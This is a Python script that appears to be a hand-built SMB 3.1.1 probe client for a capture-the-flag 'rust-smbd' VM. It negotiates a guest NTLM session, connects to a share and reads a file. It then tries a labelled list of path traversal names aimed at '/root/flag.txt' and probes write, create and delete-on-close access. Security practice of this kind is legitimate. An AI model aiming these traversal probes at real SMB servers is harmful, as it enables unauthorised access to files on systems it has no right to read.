#!/usr/bin/env python3
"""Minimal raw SMB 3.1.1 probe client for the CTF rust-smbd VM."""
import argparse
import os
import socket
import struct

SMB2 = b"\xfeSMB"
SMB2_NEGOTIATE = 0x0000
SMB2_SESSION_SETUP = 0x0001
SMB2_LOGOFF = 0x0002
SMB2_TREE_CONNECT = 0x0003
SMB2_CREATE = 0x0005
SMB2_READ = 0x0008
SMB2_FLAGS_RELATED = 0x4
STATUS_MORE = 0xC0000016


def hdr(cmd, mid, sid=0, tid=0, flags=0, credit=1, credits=10, next=0):
    return struct.pack(
        "<4sHHIHHIIQIIQ16s", SMB2, 64, credit, 0, cmd, credits,
        flags, next, mid, 0, tid, sid, b"\0" * 16,
    )


def send(stream, payload):
    n = len(payload)
    stream.sendall(bytes([0, (n >> 16) & 0xFF, (n >> 8) & 0xFF, n & 0xFF]) + payload)
    h = b""
    while len(h) < 4:
        d = stream.recv(4 - len(h))
        if not d:
            raise EOFError("closed waiting NetBIOS header")
        h += d
    ln = (h[1] << 16) | (h[2] << 8) | h[3]
    buf = b""
    while len(buf) < ln:
        d = stream.recv(ln - len(buf))
        if not d:
            raise EOFError("closed waiting body")
        buf += d
    return buf


def parse_resp(buf):
    (_, _, _, status, cmd, _, flags, next_cmd, mid,
     _, tid, sid, _) = struct.unpack_from("<4sHHIHHIIQIIQ16s", buf, 0)
    return dict(status=status, cmd=cmd, flags=flags, next=next_cmd, mid=mid,
                tid=tid, sid=sid, body=buf[64:])


def ntlm_type1():
    return b"NTLMSSP\0" + struct.pack("<II", 1, 0x00088207) + b"\0" * 8


def ntlm_type3_guest(user="guest"):
    def secbuf(off, data):
        return struct.pack("<HHI", len(data), len(data), off if data else 0)

    data = user.encode()
    fields = data
    u_off = 64 if data else 0
    msg = (b"NTLMSSP\0" + struct.pack("<I", 3)
           + secbuf(0, b"") + secbuf(0, b"") + secbuf(0, b"")
           + secbuf(u_off, data) + secbuf(0, b"") + secbuf(0, b"")
           + struct.pack("<I", 0))
    assert len(msg) == 64
    return msg + fields


def build_negotiate(mid):
    body = struct.pack("<HHHHI", 36, 1, 1, 0, 0x44) + b"\x11" * 16
    body += struct.pack("<IHH", 104, 2, 0)
    buf = hdr(SMB2_NEGOTIATE, mid) + body + struct.pack("<H", 0x0311) + b"\0" * 2
    ctx1 = struct.pack("<HH", 1, 38) + b"\0" * 4 + struct.pack("<HHH", 1, 32, 1) + b"\x22" * 32
    ctx2 = struct.pack("<HH", 2, 4) + b"\0" * 4 + struct.pack("<HH", 1, 2)
    return buf + ctx1 + b"\0" * 2 + ctx2


def build_session_setup(mid, sid, secbuf):
    body = struct.pack("<HBBIIHHQ", 25, 0, 1, 0x44, 0, 88, len(secbuf), 0)
    return hdr(SMB2_SESSION_SETUP, mid, sid=sid) + body + secbuf


def build_tree_connect(mid, sid, unc):
    b = unc.encode("utf-16le")
    return hdr(SMB2_TREE_CONNECT, mid, sid=sid) + struct.pack("<HHHH", 9, 0, 72, len(b)) + b


def build_create(mid, sid, tid, name, desired_access=0x80, disp=1, options=0, flags=0, next=0):
    b = name.encode("utf-16le")
    fixed = struct.pack(
        "<HBBIQQIIIIIHHII", 57, 0, 2, 0, 0, 0,
        desired_access, 0x80, 7, disp, options, 120, len(b), 0, 0,
    )
    return hdr(SMB2_CREATE, mid, sid=sid, tid=tid, flags=flags, next=next) + fixed + b


def build_read(mid, sid, tid, fid_p, fid_v, offset=0, length=4096, flags=0, next=0):
    body = struct.pack("<HBBIQQQI", 49, 0, 0, length, offset, fid_p, fid_v, 0)
    return hdr(SMB2_READ, mid, sid=sid, tid=tid, flags=flags, next=next) + body.ljust(48, b"\0")


def parse_create_resp(resp):
    return (struct.unpack_from("<Q", resp["body"], 64)[0],
            struct.unpack_from("<Q", resp["body"], 72)[0])


def parse_read_resp(resp):
    n = struct.unpack_from("<I", resp["body"], 4)[0]
    return resp["body"][16:16 + n]


class Client:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=5)
        self.mid = 0

    def next_mid(self):
        m = self.mid
        self.mid += 1
        return m

    def negotiate(self):
        r = parse_resp(send(self.s, build_negotiate(self.next_mid())))
        assert r["status"] == 0, hex(r["status"])

    def guest_session(self):
        r1 = parse_resp(send(self.s, build_session_setup(self.next_mid(), 0, ntlm_type1())))
        assert r1["status"] == STATUS_MORE, hex(r1["status"])
        self.sid = r1["sid"]
        r2 = parse_resp(send(self.s, build_session_setup(self.next_mid(), self.sid, ntlm_type3_guest())))
        assert r2["status"] == 0, hex(r2["status"])

    def tree_connect(self, share="public"):
        r = parse_resp(send(self.s, build_tree_connect(self.next_mid(), self.sid, r"\\victim\%s" % share)))
        assert r["status"] == 0, hex(r["status"])
        self.tid = r["tid"]

    def create(self, name, **kw):
        return parse_resp(send(self.s, build_create(self.next_mid(), self.sid, self.tid, name, **kw)))

    def read(self, fid_p, fid_v, offset=0, length=4096):
        return parse_resp(send(self.s, build_read(self.next_mid(), self.sid, self.tid, fid_p, fid_v, offset, length)))


def cstatus(r):
    return "%08x" % r["status"]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=os.environ.get("SMB_HOST", "127.0.0.1"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("SMB_PORT", "1445")))
    args = ap.parse_args()

    c = Client(args.host, args.port)
    c.negotiate()
    c.guest_session()
    c.tree_connect()
    print("negotiated/guest/tree ok sid=%#x tid=%d" % (c.sid, c.tid))

    r = c.create("readme.txt")
    print("open readme:", cstatus(r))
    if r["status"] == 0:
        fp, fv = parse_create_resp(r)
        rr = c.read(fp, fv)
        print("read:", cstatus(rr), repr(parse_read_resp(rr)[:80]))

    attacks = [
        "..\\..\\root\\flag.txt", "../root/flag.txt", "/root/flag.txt",
        "\\root\\flag.txt", "sub/../../root/flag.txt", "readme.txt:ads",
        "C:\\root\\flag.txt", "....//root/flag.txt", ".\\..\\root\\flag.txt",
        "readme.txt\x00", "..", ".",
    ]
    for a in attacks:
        r = c.create(a, desired_access=0x01)
        print("create %-28r -> %s" % (a, cstatus(r)))

    print("open readme with WRITE_DATA ->", cstatus(c.create("readme.txt", desired_access=0x02)))
    print("create newfile ->", cstatus(c.create("newfile.txt", desired_access=0x02, disp=3)))
    print("open readme FILE_DELETE_ON_CLOSE ->",
          cstatus(c.create("readme.txt", desired_access=0x01, options=0x1000)))


if __name__ == "__main__":
    main()
